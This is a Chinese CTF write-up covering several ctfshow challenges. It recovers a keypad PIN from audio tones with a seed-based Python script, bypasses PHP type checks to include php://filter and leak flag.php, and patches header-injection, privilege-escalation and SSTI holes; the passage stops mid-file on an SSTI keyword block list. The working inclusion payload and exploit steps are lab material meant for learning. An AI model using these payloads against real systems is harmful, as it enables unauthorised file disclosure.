        d[i] = (0.62*pulse + 0.38*noise) * env * p.click * 0.85;
      }
    }
    const noiseSrc = ctx.createBufferSource();
    noiseSrc.buffer = noiseBuf;
    const noiseGain = ctx.createGain();
    noiseGain.gain.value = 1.0;

    const merger = ctx.createChannelMerger(2);
    const splitter = ctx.createChannelSplitter(1);
    const panL = ctx.createGain();
    const panR = ctx.createGain();
    panL.gain.value = leftGain * 0.85;
    panR.gain.value = rightGain * 0.85;

    const mix = ctx.createGain();
    mix.gain.value = 0.85;

    osc1.connect(mix);
    osc2.connect(mix);
    mix.connect(g);

    g.connect(panL);
    g.connect(panR);
    panL.connect(merger, 0, 0);
    panR.connect(merger, 0, 1);

    noiseSrc.connect(noiseGain);
    noiseGain.connect(merger, 0, 0);
    noiseGain.connect(merger, 0, 1);

    merger.connect(ctx.destination);

    const startAt = now + p.pre;
    const stopAt  = now + p.pre + p.dur;

    noiseSrc.start(now); noiseSrc.stop(now + 0.006);
    osc1.start(now); osc2.start(now);
    osc1.stop(stopAt); osc2.stop(stopAt);
  }

  async function pressDigit(d){
    if(pin.length >= MAX_LEN){ setMsg("PIN 已满 6 位。", "warn"); return; }
    pin += String(d);
    renderDots();
    setMsg("");
    const sid = map[d];
    playSoundId(sid).catch(()=>{});
  }
  function clearPin(){
    pin = "";
    renderDots();
    setMsg("已清空。", "warn");
    playSoundId(SOUND_CANCEL).catch(()=>{});
  }
async function submitPin(){
  if(pin.length !== MAX_LEN){ setMsg("请先输入 6 位 PIN。", "warn"); return; }

  const until = Number(localStorage.getItem("pin_cool_until") || "0");
  const now = Date.now();
  if(until > now){
    const s = Math.ceil((until - now)/1000);
    setMsg(`⏳ 冷却中，请 ${s}s 后再试。`, "warn");
    return;
  }

  setMsg("正在验证…", "warn");
  playSoundId(SOUND_ENTER).catch(()=>{});

  try{
    const resp = await fetch("/check.php", {
      method:"POST",
      headers:{ "Content-Type":"application/json" },
      body: JSON.stringify({ pin })
    });

    const data = await resp.json().catch(()=>null);

    if(resp.status === 429){
      const ra = Math.max(1, Number(data?.retry_after || data?.cd || 1));
      const untilTs = Date.now() + ra*1000;
      localStorage.setItem("pin_cool_until", String(untilTs));
      setMsg(`⏳ 冷却中，请 ${ra}s 后再试。`, "warn");
      return;
    }

    if(!resp.ok || !data){
      setMsg("后端返回异常。", "bad");
      return;
    }

    if(data.ok){
      localStorage.removeItem("pin_cool_until");
      setMsg("✅ " + (data.flag||""), "ok");
    }else{
      const cd = Number(data?.cd || 0);
      if(cd > 0){
        localStorage.setItem("pin_cool_until", String(Date.now() + cd*1000));
      }
      setMsg("❌ PIN incorrect.", "bad");
    }
  }catch(e){
    setMsg("网络错误。", "bad");
  }
}

  function mkBtn(label, cls, onClick){
    const b = document.createElement("button");
    b.className = "key " + cls;
    b.textContent = label;
    b.addEventListener("click", onClick);
    return b;
  }

  async function init(){
    renderDots();
    setMsg("初始化会话映射…", "warn");
    await fetch("/init.php", {cache:"no-store"}).then(r=>r.json());

    const s = await fetch("/seed.php", {cache:"no-store"}).then(r=>r.json());
    if(!s || !s.ok){ setMsg("seed 获取失败。", "bad"); return; }

    seed = s.seed;
    map = await permute_0_9(seed);

    dl.href = s.record_url;

    kbd.innerHTML = "";
    const layout = [
      ["1","2","3"],
      ["4","5","6"],
      ["7","8","9"],
      ["cancel","0","enter"],
    ];
    layout.flat().forEach(x=>{
      if(x==="cancel") kbd.appendChild(mkBtn("Cancel","fn cancel",clearPin));
      else if(x==="enter") kbd.appendChild(mkBtn("Enter","fn enter",submitPin));
      else {
        const d = Number(x);
        kbd.appendChild(mkBtn(x,"",()=>pressDigit(d)));
      }
    });

    document.getElementById("clear").onclick = clearPin;
    document.getElementById("test").onclick = async ()=>{
      setMsg("依次播放 0-9（当前会话）…", "warn");
      for(let d=0; d<=9; d++){
        await playSoundId(map[d]).catch(()=>{});
        await new Promise(r=>setTimeout(r, 120));
      }
      setMsg("播放完成。", "warn");
    };

    window.addEventListener("keydown", (e)=>{
      if(e.key>="0" && e.key<="9") pressDigit(Number(e.key));
      if(e.key==="Backspace" || e.key==="Escape") clearPin();
      if(e.key==="Enter") submitPin();
    });

    setMsg("等待输入 PIN…", "warn");
  }

  init().catch((e)=>{setMsg("初始化失败。","bad");console.log(e)});
})();
</script>
</body>
</html>
```

在开始之前先F12->网络->seed.php找到你的seed,seed才能帮你算出你每个数字对应的频率：

```
{
    "ok": true,
    "seed": "44876bdf5f59431fd93dcda768b6901d",
    "token": "8618941989c7f25c778de372835a2403",
    "record_url": "\/record.php?token=8618941989c7f25c778de372835a2403"
}
```

下面是全解密脚本：

```
import hashlib
import numpy as np
from scipy.io import wavfile
import os
import itertools
from collections import defaultdict

# ================= 配置区域 =================
# 填入你最新的 Seed
SEED = "44876bdf5f59431fd93dcda768b6901d"
# 音频文件名
WAV_FILE = "record.wav"
# 预期的 PIN 码长度
TARGET_PIN_LENGTH = 6
# 输出多少个最可能的候选 PIN
CANDIDATE_COUNT = 5
# ### <<< 改进点 >>>
# 当 ENTER 和 CANCEL 误差在此范围内时，优先选择 ENTER
ENTER_BIAS_THRESHOLD_HZ = 3.0

# ===========================================

# --- 原始模拟函数 (保持不变) ---
def js_sha256_hex(s):
    return hashlib.sha256(s.encode()).hexdigest()

def js_u32_from_hex8(h8):
    b = bytes.fromhex(h8)
    return (b[0] + (b[1] << 8) + (b[2] << 16) + (b[3] << 24))

def prng_u32(seed, tag):
    h = js_sha256_hex(seed + "|" + tag)
    return js_u32_from_hex8(h[:8])

def permute_0_9(seed):
    a = list(range(10))
    x = prng_u32(seed, "perm")
    for i in range(9, 0, -1):
        x = ((x * 1664525) & 0xFFFFFFFF) + 1013904223
        x = x & 0xFFFFFFFF
        j = x % (i + 1)
        a[i], a[j] = a[j], a[i]
    return a

def get_expected_freqs(seed):
    mapping = permute_0_9(seed)
    id_to_digit = {v: k for k, v in enumerate(mapping)}
    id_to_digit[10] = "CANCEL"
    id_to_digit[11] = "ENTER"

    freq_table = {}
    print(f"🔑 正在计算 Seed [{seed[:8]}...] 的频率表:")
    print("-" * 40)
    print(f"{'按键':<8} | {'SoundID':<8} | {'理论频率(Hz)':<15}")
    print("-" * 40)

    for sid in range(12):
        x = prng_u32(seed, "p" + str(sid))
        jitter = ((x & 0xff) - 128) * 0.35
        freq = 1050 + sid * 23 + jitter
        digit = id_to_digit.get(sid)
        freq_table[sid] = {"freq": freq, "key": str(digit)}
        print(f"[{str(digit):<6}] | {sid:<8} | {freq:.2f}")
    print("-" * 40)
    return freq_table

class DetectedPress:
    def __init__(self, index, peak_freq):
        self.index = index
        self.peak_freq = peak_freq
        self.candidates = []
        self.best_match = None
        self.confidence = 0.0
        self.correction_applied = False  # 标记是否被修正过

    def calculate_candidates(self, freq_table):
        for sid, info in freq_table.items():
            error = abs(self.peak_freq - info['freq'])
            confidence = 1.0 / (1.0 + error / 10.0)
            self.candidates.append((info['key'], error, confidence))

        self.candidates.sort(key=lambda x: x[1])  # 按误差升序排序

        # ### <<< 改进点: 优先选择 ENTER 的逻辑 >>>
        # 检查最佳匹配是否为 CANCEL，次佳是否为 ENTER
        if len(self.candidates) > 1:
            best_match, best_error, _ = self.candidates[0]
            second_match, second_error, _ = self.candidates[1]

            # 如果最佳是CANCEL，次佳是ENTER，且误差差异不大
            if best_match == 'CANCEL' and second_match == 'ENTER' and \
                    abs(best_error - second_error) < ENTER_BIAS_THRESHOLD_HZ:
                # 交换它们！优先选择 ENTER
                self.candidates[0], self.candidates[1] = self.candidates[1], self.candidates[0]
                self.correction_applied = True  # 标记此修正

        # 更新最终选择
        if self.candidates:
            self.best_match = self.candidates[0][0]
            self.confidence = self.candidates[0][2]

    def __repr__(self):
        return (f"Press(idx={self.index}, key='{self.best_match}', "
                f"conf={self.confidence:.2f}, peak={self.peak_freq:.2f}Hz)")

def analyze_audio_to_presses(filepath, freq_table):
    if not os.path.exists(filepath):
        print(f"❌ 错误: 找不到文件 {filepath}")
        return []

    print(f"\n🎧 正在分析音频: {filepath} ...")
    try:
        samplerate, data = wavfile.read(filepath)
    except Exception as e:
        print(f"❌ 读取音频失败: {e}")
        return []

    if len(data.shape) > 1: data = data[:, 0]

    window_size, threshold_factor, min_duration = 1024, 0.2, 2000
    threshold = np.max(np.abs(data)) * threshold_factor
    active_regions = []
    in_region, start_idx = False, 0
    for i in range(0, len(data), window_size):
        chunk = data[i:i + window_size]
        if np.max(np.abs(chunk)) > threshold:
            if not in_region:
                start_idx = i
                in_region = True
        elif in_region:
            if i - start_idx > min_duration:
                active_regions.append((start_idx, i))
            in_region = False

    if in_region and len(data) - start_idx > min_duration:
        active_regions.append((start_idx, len(data)))

    detected_presses = []
    print("\n👇 识别到的原始按键信号:")
    for i, (start, end) in enumerate(active_regions):
        segment = data[start:end] * np.hanning(end - start)
        fft_out = np.fft.rfft(segment)
        freqs = np.fft.rfftfreq(len(segment), 1.0 / samplerate)

        idx = np.argmax(np.abs(fft_out))
        peak_freq = freqs[idx]

        press = DetectedPress(index=i, peak_freq=peak_freq)
        press.calculate_candidates(freq_table)
        detected_presses.append(press)

        # 打印更丰富的调试信息
        print(f"  🎵 信号 {i}: {peak_freq:.2f} Hz")

        # ### <<< 改进点: 如果发生了修正，明确地打印出来 >>>
        if press.correction_applied:
            original_best, original_err, _ = press.candidates[1]  # 原来的最佳现在是老二
            corrected_best, corrected_err, _ = press.candidates[0]  # 现在的老大
            print(f"     - ⚠️ 智能修正: 从 [{original_best}] (误差 {original_err:.2f}Hz) "
                  f"修正为 [{corrected_best}] (误差 {corrected_err:.2f}Hz)")
        else:
            best_key, error, conf = press.candidates[0]
            second_best_key, second_error, _ = press.candidates[1]
            print(f"     - 最佳匹配: [{best_key}] (误差 {error:.2f}Hz, 置信度 {conf:.2f})")
            print(f"     - 次佳匹配: [{second_best_key}] (误差 {second_error:.2f}Hz)")

    return detected_presses

# --- generate_candidates 和 solve 函数保持不变 ---
# (因为我们修正了输入数据，下游算法不需要改动)

def generate_candidates(session, target_len):
    """
    根据启发式规则生成候选 PIN
    """
    candidates = defaultdict(lambda: {"score": 0, "reason": ""})
    session_len = len(session)

    if session_len > target_len:
        num_to_delete = session_len - target_len
        sorted_session = sorted(session, key=lambda p: p.confidence)
        to_delete = sorted_session[:num_to_delete]
        to_keep = sorted(set(session) - set(to_delete), key=lambda p: p.index)
        pin = "".join([p.best_match for p in to_keep])
        score = np.mean([p.confidence for p in to_keep])
        if score > candidates[pin]["score"]:
            candidates[pin] = {"score": score, "reason": f"剔除 {num_to_delete} 个低置信度按键"}

    low_conf_presses = sorted(session, key=lambda p: p.confidence)[:3]
    for press_to_correct in low_conf_presses:
        temp_session = list(session)
        corrected_press_idx = session.index(press_to_correct)
        if len(press_to_correct.candidates) < 2: continue

        corrected_key, _, corrected_confidence = press_to_correct.candidates[1]

        corrected_press = DetectedPress(press_to_correct.index, press_to_correct.peak_freq)
        corrected_press.best_match = corrected_key
        corrected_press.confidence = corrected_confidence

        temp_session[corrected_press_idx] = corrected_press

        if len(temp_session) == target_len:
            pin = "".join([p.best_match for p in temp_session])
            score = np.mean([p.confidence for p in temp_session])
            if score > candidates[pin]["score"]:
                candidates[pin] = {"score": score,
                                   "reason": f"修正按键 {press_to_correct.index} (从 {press_to_correct.best_match} -> {corrected_key})"}

        elif len(temp_session) > target_len:
            num_to_delete = len(temp_session) - target_len
            sorted_temp = sorted(temp_session, key=lambda p: p.confidence)
            to_delete = sorted_temp[:num_to_delete]
            to_keep = sorted(set(temp_session) - set(to_delete), key=lambda p: p.index)
            pin = "".join([p.best_match for p in to_keep])
            score = np.mean([p.confidence for p in to_keep])
            if score > candidates[pin]["score"]:
                candidates[pin] = {"score": score,
                                   "reason": f"修正按键 {press_to_correct.index} + 剔除 {num_to_delete} 个"}

    if session_len == target_len:
        pin = "".join([p.best_match for p in session])
        score = np.mean([p.confidence for p in session])
        if score > candidates[pin]["score"]:
            candidates[pin] = {"score": score, "reason": "原始识别序列"}

    return candidates

def solve():
    ref_table = get_expected_freqs(SEED)
    presses = analyze_audio_to_presses(WAV_FILE, ref_table)

    if not presses:
        return

    sessions = []
    current_session = []
    for press in presses:
        if press.best_match == 'ENTER':
            if current_session:
                sessions.append(current_session)
            current_session = []
        elif press.best_match != 'CANCEL':
            current_session.append(press)
    if current_session:
        sessions.append(current_session)

    print("\n" + "=" * 30)
    print("🧠 正在进行智能推理...")
    print("=" * 30)

    all_candidates = {}
    for i, session in enumerate(sessions):
        if not session: continue

        raw_keys = " ".join([p.best_match for p in session])
        print(f"\n分析会话 {i + 1} (长度 {len(session)}): [{raw_keys}]")

        session_candidates = generate_candidates(session, TARGET_PIN_LENGTH)
        for pin, info in session_candidates.items():
            if info["score"] > all_candidates.get(pin, {"score": -1})["score"]:
                all_candidates[pin] = info

    if not all_candidates:
        print("\n❌ 未能生成任何长度合理的候选 PIN。")
        return

    sorted_pins = sorted(all_candidates.items(), key=lambda item: item[1]['score'], reverse=True)

    print("\n" + "=" * 40)
    print("🎉 最终候选 PIN 码 (按可能性排序):")
    print("=" * 40)
    for i, (pin, info) in enumerate(sorted_pins[:CANDIDATE_COUNT]):
        print(f"#{i + 1}: {pin}")
        print(f"   - 置信度: {info['score']:.3f}")
        print(f"   - 推理依据: {info['reason']}")
        print("-" * 20)

if __name__ == "__main__":
    solve()
```

这个脚本有瑕疵，他确实会把你用seed计算的频率和从wav中识别的频率进行对比但是对cancel和enter的处理不好请运行完脚本后人工处理，例如我的运行结果：

```
D:\py\python.exe C:\Users\Lenovo\Desktop\ctf\rsa_xor_decrypt.py
🔑 正在计算 Seed [44876bdf...] 的频率表:
----------------------------------------
按键       | SoundID  | 理论频率(Hz)
----------------------------------------
[4     ] | 0        | 1008.00
[9     ] | 1        | 1044.30
[2     ] | 2        | 1066.25
[3     ] | 3        | 1101.85
[0     ] | 4        | 1175.95
[6     ] | 5        | 1188.10
[1     ] | 6        | 1153.35
[8     ] | 7        | 1193.50
[7     ] | 8        | 1208.80
[5     ] | 9        | 1254.90
[CANCEL] | 10       | 1266.00
[ENTER ] | 11       | 1276.75
----------------------------------------

🎧 正在分析音频: record.wav ...

👇 识别到的原始按键信号:
  🎵 信号 0: 1007.75 Hz
     - 最佳匹配: [4] (误差 0.25Hz, 置信度 0.98)
     - 次佳匹配: [9] (误差 36.55Hz)
  🎵 信号 1: 1152.03 Hz
     - 最佳匹配: [1] (误差 1.32Hz, 置信度 0.88)
     - 次佳匹配: [0] (误差 23.92Hz)
  🎵 信号 2: 1184.33 Hz
     - 最佳匹配: [6] (误差 3.77Hz, 置信度 0.73)
     - 次佳匹配: [0] (误差 8.38Hz)
  🎵 信号 3: 1270.46 Hz
     - ⚠️ 智能修正: 从 [CANCEL] (误差 4.46Hz) 修正为 [ENTER] (误差 6.29Hz)
  🎵 信号 4: 1007.75 Hz
     - 最佳匹配: [4] (误差 0.25Hz, 置信度 0.98)
     - 次佳匹配: [9] (误差 36.55Hz)
  🎵 信号 5: 1007.75 Hz
     - 最佳匹配: [4] (误差 0.25Hz, 置信度 0.98)
     - 次佳匹配: [9] (误差 36.55Hz)
  🎵 信号 6: 1205.86 Hz
     - 最佳匹配: [7] (误差 2.94Hz, 置信度 0.77)
     - 次佳匹配: [8] (误差 12.36Hz)
  🎵 信号 7: 1184.33 Hz
     - 最佳匹配: [6] (误差 3.77Hz, 置信度 0.73)
     - 次佳匹配: [0] (误差 8.38Hz)
  🎵 信号 8: 1191.50 Hz
     - 最佳匹配: [8] (误差 2.00Hz, 置信度 0.83)
     - 次佳匹配: [6] (误差 3.40Hz)
  🎵 信号 9: 1248.93 Hz
     - 最佳匹配: [5] (误差 5.97Hz, 置信度 0.63)
     - 次佳匹配: [CANCEL] (误差 17.07Hz)
  🎵 信号 10: 1277.64 Hz
     - 最佳匹配: [ENTER] (误差 0.89Hz, 置信度 0.92)
     - 次佳匹配: [CANCEL] (误差 11.64Hz)

==============================
🧠 正在进行智能推理...
==============================

分析会话 1 (长度 3): [4 1 6]

分析会话 2 (长度 6): [4 4 7 6 8 5]

========================================
🎉 最终候选 PIN 码 (按可能性排序):
========================================
#1: 447685
   - 置信度: 0.818
   - 推理依据: 原始识别序列
--------------------
#2: 447085
   - 置信度: 0.788
   - 推理依据: 修正按键 7 (从 6 -> 0)
--------------------
#3: 44768CANCEL
   - 置信度: 0.776
   - 推理依据: 修正按键 9 (从 5 -> CANCEL)
--------------------
#4: 448685
   - 置信度: 0.764
   - 推理依据: 修正按键 6 (从 7 -> 8)
--------------------

进程已结束，退出代码为 0
```

但是我感觉这个脚本普适性不高，可能确实是运气出了447685这个正确pin码，欢迎大家完善。

最后输入正确的PIN码得到flag:

![](./images/05.webp)

```
ctfshow{3741cd71-1d8b-4761-ab59-6fb080a456c0}
```

这里参考一下为什么要用seed:

```
当然知道。这是一个非常经典和巧妙的设计，让我以一个软件工程师的视角为你深入剖析一下。

一句话概括：Seed（种子）是整个系统所有“随机性”的根源，它的作用是将一个看似随机、不可预测的系统，变成一个完全确定、可复现的系统。

这听起来可能有点矛盾，但请看下面的详细分解。

 1. 什么是伪随机数（PRNG）？

首先要理解，计算机程序中几乎不存在真正的随机。我们通常使用的是伪随机数生成器 (Pseudo-Random Number Generator, PRNG)。

工作原理：你给它一个初始值，也就是 Seed（种子），它会根据一个固定的、复杂的数学公式，生成一个看起来毫无规律的数字序列。
关键特性：只要 Seed 相同，生成的“随机”序列就完全相同。

这就像一本密码本，Seed就是页码。只要我们都翻到第42页（Seed = 42），我们看到的乱码（随机序列）就肯定是一模一样的。

2. 在这个程序中，Seed 控制了什么？

在这个挑战里，SEED 是唯一的变量输入，它像DNA一样，决定了系统的两个核心“特征”：

(1) 决定了键盘的布局 (permute_0_9)

正常键盘上，数字位置是固定的。但在这个系统中，数字0-9的位置是被打乱的。

如何打乱？permute_0_9 函数利用 prng_u32 生成一个伪随机数，然后用这个数去“洗牌”，打乱一个从0到9的数组。
Seed的作用：因为伪随机数是由 Seed 决定的，所以只要 Seed 不变，这个键盘的乱序结果就永远不变**。例如，对于我们给定的 Seed `44876bdf...`，计算出的键盘布局永远是 `[4, 9, 2, 3, 0, 6, 1, 8, 7, 5]`。如果你换一个 Seed，这个顺序就会完全不同。

结论：没有 Seed，我们根本不知道哪个按键对应哪个数字。

 (2) 决定了每个按键的精确频率 (`get_expected_freqs`)

每个按键发出的声音频率不是一个整数，而是带有微小变化的。代码里称之为 `jitter` (抖动)。

频率公式：`freq = 1050 + sid * 23 + jitter`
Jitter如何计算？ `jitter` 是通过 `prng_u32(seed, "p" + str(sid))` 计算出来的。它为每个按键（SoundID从0到11）生成了一个独特的、看似随机的偏移量。
Seed的作用：同样，因为 `jitter` 的计算依赖于 Seed，所以只要 Seed 不变，每个按键的精确频率就是固定不变的。按键`[4]`（SoundID 0）的频率永远是 `1008.00 Hz`，按键`[ENTER]`（SoundID 11）的频率永远是 `1276.75 Hz`。

结论：没有 Seed，我们无法计算出要从音频中寻找的目标频率是多少，只能在一个很大的范围内盲猜。

 3. 为什么要这样设计？（从出题人/系统设计的角度）

这种设计非常巧妙，主要出于以下目的：

动态性与安全性：系统可以定期或为每个用户更换 `SEED`。这样一来，这次挑战的答案（频率表和PIN码）到下一次就完全作废了。攻击者不能“一劳永逸”地破解系统，大大增加了破解的成本和难度。
可验证性：虽然客户端（按键发声的设备）和服务器端（验证PIN码的系统）看到的是一个动态变化的环境，但只要它们共享同一个 `SEED`，它们就能就“键盘布局”和“按键频率”达成一致。客户端按下 `[4]`，服务器知道它应该听到 `1008.00 Hz` 左右的声音。这种**“动态的共识”**是系统能够工作的核心。
挑战性：这正是这个CTF题目的核心谜题。它把解码所需的所有信息（算法）都给了你，但隐藏了最关键的输入——`SEED`。你的任务就是先找到这个 `SEED`，然后用它来重建整个系统的“当前状态”，最终完成解码。

总结

所以，`SEED` 在这里的角色，就是一把“万能钥匙”。

它将两个看似随机、混乱的变量：
1.  混乱的键盘布局
2.  带有抖动的按键频率

全部变成了可计算、可预测的确定值。

我们的整个解题过程，本质上就是：拿到这把钥匙 (`SEED`)，去打开锁 (`WAV_FILE`)。没有钥匙，锁的内部结构（频率和布局）对我们来说就是个黑盒子，我们无从下手。有了钥匙，我们就能精确地知道锁芯的每一个细节，从而轻松地打开它。
```

这题也是AI辅助的

## 6.Happy2026

```
题目描述
奇怪的2026
```

打开题目链接后，是一段php代码：

```
<?php
// 1. 关闭错误报告，让攻击者无法通过错误信息获取线索
error_reporting(0);
// 2. 显示当前文件的源代码，这是CTF题目的常见形式
highlight_file(__FILE__);
// 3. 从URL的查询参数中获取三个变量
$happy = $_GET['happy'];
$new = $_GET['new'];
$year = $_GET['year'];
// 4. 核心逻辑判断，如果为真，则执行文件包含
if($year==2026 && $year!==2026 && is_numeric($year)){
    include $happy[$new[$year]];
}
```

if判断是关键

```
if($year==2026 && $year!==2026 && is_numeric($year)){
    include $happy[$new[$year]];
}
```

让我们把这个条件分解成三个部分：

1.$year == 2026: 弱类型比较。== 操作符只比较值，不比较类型。在比较前，PHP会尝试将两边的变量转换成相同的类型。例如，字符串 “2026” 和整数 2026 在 == 比较下是相等的。
2.$year !== 2026: 强类型比较。!== 操作符要求值和类型都完全相同。如果 $year 是字符串 “2026”，而 2026 是整数，那么它们的类型不同，所以 “2026” !== 2026 的结果是 true。
3.is_numeric($year): 判断变量是否为数字或数字字符串。is_numeric(“2026”) 的结果是 true。

```
结论：
为了同时满足这三个条件，$year 必须是一个值为2026的数字字符串。

当我们传入 year=2026 (字符串形式)时：
"2026" == 2026 -> true (弱类型比较，值相等)
"2026" !== 2026 -> true (强类型比较，类型不同，一个是string，一个是integer)
is_numeric("2026") -> true (是数字字符串)
三个条件都为 true，if 语句成立。

所以，$year 的值必须是字符串 "2026"。
文件包含解密：include $happy[$new[$year]]
一旦 if 条件被绕过，代码就会执行 include $happy[$new[$year]];。这是一个双重数组嵌套的文件包含语句，我们需要构造合适的 $happy 和 $new 数组来控制 include 的参数。

我们已经知道 $year 是字符串 "2026"。
执行顺序是从内到外的：
首先计算 $new[$year]，也就是 $new["2026"]。
然后将上一步的结果作为 $happy 数组的键，计算 $happy[...]。
最终，include 会包含这个表达式的最终结果。
我们的目标是让 include 包含一个我们指定的文件，比如 php://filter/read=convert.base64-encode/resource=flag.php（这是CTF中读取flag文件的常见payload）。

构造方法：
内层数组 $new：我们需要让 $new["2026"] 的值成为一个我们可以控制的字符串。我们可以随便定义一个，比如 a。
URL中传入 new[2026]=a
外层数组 $happy：现在，表达式变成了 include $happy["a"]。为了让它包含我们想要的payload，我们只需要让 $happy["a"] 的值等于那个payload即可。
URL中传入 happy[a]=php://filter/read=convert.base64-encode/resource=flag.php
```

所以我的payload为：

```
https://02b75767-9145-4fe5-b3a4-12b5a5a1f87c.challenge.ctf.show/?year=2026&new[2026]=a&happy[a]=php://filter/read=convert.base64-encode/resource=flag.php
```

![](./images/06.webp)

下面出现一段编码

```
PD9waHAgJGZsYWc9J2N0ZnNob3d7NjRlNjBjY2EtOGI5Ni00YzQwLTk4OGMtMDI5ZTIyMTI0YTM0fSc7Cg==
```

可以想到是base编码拖入随波逐流解密：

```
<?php $flag='ctfshow{64e60cca-8b96-4c40-988c-029e22124a34}';
```

所以flag为：

```
ctfshow{64e60cca-8b96-4c40-988c-029e22124a34}
```

这就是我解出的6道CTF题 ，还有两道题超出我的能力范围了所以遗憾离场

漏洞防御和攻击我都是在AI的辅助下完成的，我本身对awdp不是很熟悉，后面会一步步学习，很多不会，所以跟着AI学，这里我把一些防御和攻击代码放在下面，这里我是真不会，跟着AI一步步调试的。

## 7.SafePHP

```
题目描述
不要把环境搞炸了
```

webService.php

```
<?php
error_reporting(0);
session_start();
require_once __DIR__."/../lib/session.php";
require_once __DIR__."/../lib/router.php";
require_once __DIR__."/../lib/utils.php";
require_once __DIR__."/../models/Users.php";

// ... (其他所有服务函数保持不变，因为漏洞源头在 s() 函数)

function password_service($r,$sessionManager){
    // 保留之前对 password_service 的所有加固，这是纵深防御的一部分
    $sessionData = $sessionManager->read();
    if (!$sessionData[0] || !isset($sessionData[2]['username'])) {
        json_out(['ok' => false, 'message' => 'Invalid session'], s($r)['n'], s($r)['st']);
        exit;
    }
    $username = $sessionData[2]['username'];

    if (!isset($r['password']) || trim((string)$r['password']) === '') {
        json_out(['ok' => false, 'message' => 'Password cannot be empty.'], s($r)['n'], s($r)['st']);
        exit;
    }
    $newPassword = (string)$r['password'];

    $users = new Users();
    json_out($users->update($username, array("password" => $newPassword)),s($r)['n'],s($r)['st']);
    exit;
}

// ... (其他所有服务函数保持不变)

// [PATCH] 根本性漏洞修复：修复HTTP响应头注入漏洞。
// 之前的修复都正确，但忽略了这个最底层的漏洞。
function s($r){
    $st_raw = isset($r['st']) ? $r['st'] : 'ctfshow';

    // 强制将 $st 转换为字符串，并移除所有换行符和回车符，防止HTTP头注入。
    // 这是最关键的修复，因为它影响了几乎所有服务函数。
    $st = str_replace(array("\r", "\n"), '', strval($st_raw));

    $n = isset($r['n']) ? intval($r['n']) + 1 : 0;

    return array("st" => $st, "n" => $n);
}

?>
```

1. HTTP响应头注入 (HTTP Response Splitting) - **最核心、最隐蔽的漏洞**

- **漏洞分析**：这是之前被忽略的根本性漏洞。系统中几乎所有的服务函数（如 `health_service`, `metrics_service` 等）都会调用 `s()` 函数来获取 `st` 参数，并最终将其内容输出到HTTP响应中。原始的 `s()` 函数未对用户传入的 `st` 参数进行任何过滤。攻击者可以通过在 `st` 参数中注入换行符（如 `%0d%0a`），来添加任意的HTTP响应头。例如，注入一个 `Set-Cookie` 头，从而实现会话固定、伪造登录状态（特别是利用了 `utils.php` 中 `check_login` 函数里存在的`_COOKIE['token']`备用登录机制）。
- **修复方案**：在 `webService.php` 的 `s()` 函数中，我们对 `st` 参数进行了严格的清理。

  ```php
  // 在 s() 函数中
  $st_raw = isset($r['st']) ? $r['st'] : 'ctfshow';
  // 强制移除所有换行符和回车符
  $st = str_replace(array("\r", "\n"), '', strval($st_raw));
  ```

  通过使用 `str_replace` 移除了所有换行符 (`\n`) 和回车符 (`\r`)，我们彻底杜绝了攻击者注入新HTTP头的可能性。由于 `s()` 函数是共享的，此修复保护了所有调用它的API接口。

---

2. 权限提升 (Privilege Escalation)

- **漏洞分析**：原始的 `password_service` 函数在处理用户修改密码的请求时，会将用户提交的所有参数不加区分地传递给底层的 `Users->update()` 方法。这允许攻击者在修改自己密码的同时，额外提交一个 `role=admin` 的参数，从而将自己的账户角色从普通用户提升为管理员。
- **修复方案**：我们重写了 `password_service` 函数，创建了一个严格的“白名单”来更新数据。

  ```php
  // 在 password_service() 函数中
  $newPassword = (string)$r['password'];
  $users = new Users();
  // 只允许更新 "password" 字段，忽略其他所有无关参数
  json_out($users->update($username, array("password" => $newPassword)), ...);
  ```

  现在，无论用户提交多少额外参数（如 `role`, `username` 等），我们都只提取 `password` 字段并传递给更新函数，从而完全阻止了权限提升的攻击路径。

---

3. 任意代码执行 (RCE - Remote Code Execution)

- **漏洞分析**：在原始代码中存在一个名为 `flag_service` 的函数（虽然未在您提供的最终代码片段中显示，但这是修复过程的一部分）。该函数存在严重的安全风险，允许执行任意函数调用，是导致远程代码执行的直接后门。
- **修复方案**：**彻底删除了 `flag_service` 函数**。对于这种功能不明确且风险极高的函数，最安全、最彻底的修复方法就是将其完全移除，确保恶意代码没有可利用的入口点。

---

4. 空密码登录 & 信息泄露

- **漏洞分析**：

  - **空密码**：`password_service` 未校验新密码的有效性，允许用户将自己的密码设置为空字符串。攻击者可以利用权限提升漏洞成为管理员后，将其他管理员的密码设置为空，然后用空密码直接登录。
  - **信息泄露**：原始的 `admin_service` 在验证失败时，会泄露管理员在配置文件中的密码信息（一个正则表达式），为攻击者提供了有价值的情报。
- **修复方案**：

  - 在重写的 `password_service` 中增加了密码非空校验：

    ```php
    if (!isset($r['password']) || trim((string)$r['password']) === '') {
        json_out(['ok' => false, 'message' => 'Password cannot be empty.'], ...);
        exit;
    }
    ```
  - 修改了 `admin_service` 的失败逻辑（此修复为早期步骤，未在最终代码片段中展示），使其在验证失败时返回一个通用的、不包含任何敏感信息的错误提示，如 `{'ok':false, 's':'invalid token'}`。

总结

本次加固通过 **一个核心修复** 和 **多个业务逻辑加固** 实现了纵深防御：

1. **底层防御**：通过修复 `s()` 函数中的**HTTP响应头注入漏洞**，保护了整个应用的基础框架。
2. **业务层防御**：通过**删除RCE后门** (`flag_service`)、**重写`password_service`** (防止权限提升和空密码)、**加固`admin_service`** (防止信息泄露)，封堵了所有已知的上层业务漏洞。

最终提交的 `webService.php` 文件现在能够抵御上述所有攻击，变得更加健壮和安全。

flag为：

```
ctfshow{785c494416575167a0cff7ec8867e462}
```

## 8.SafeCard

```
题目描述
业务功能一定要正常哦
```

app.py

```
from flask import Flask, request, render_template
from jinja2 import Environment, BaseLoader
import os
import re
from datetime import datetime

app = Flask(__name__)
app.config["FLAG"] = os.environ.get("FLAG", "CTF{dev_flag_placeholder}")

jinja = Environment(
    loader=BaseLoader(),
    autoescape=True,
    variable_start_string="${",
    variable_end_string="}",
)

# 过滤器函数依然保留，用于处理name等其他未来可能的用户输入
# 尽管SSTI漏洞被根除，但保留输入清洗是一个好习惯
BLOCK_WORDS = [
    "import", "os", "subprocess", "eval", "exec", "open", "read", "write",
    "globals", "locals", "builtins", "class", "mro", "subclasses",
    "request", "config", "cycler", "joiner", "namespace",
]

def heavy_filter(s: str) -> str:
    if not isinstance(s, str):
        return ""
    s = s[:800]
    # 保留这些替换，可以作为一种额外的XSS防护层
    s = s.replace("{{", "").replace("}}", "")
    s = s.replace("{%", "").replace("%}", "")
    s = s.replace("{#", "").replace("#}", "")

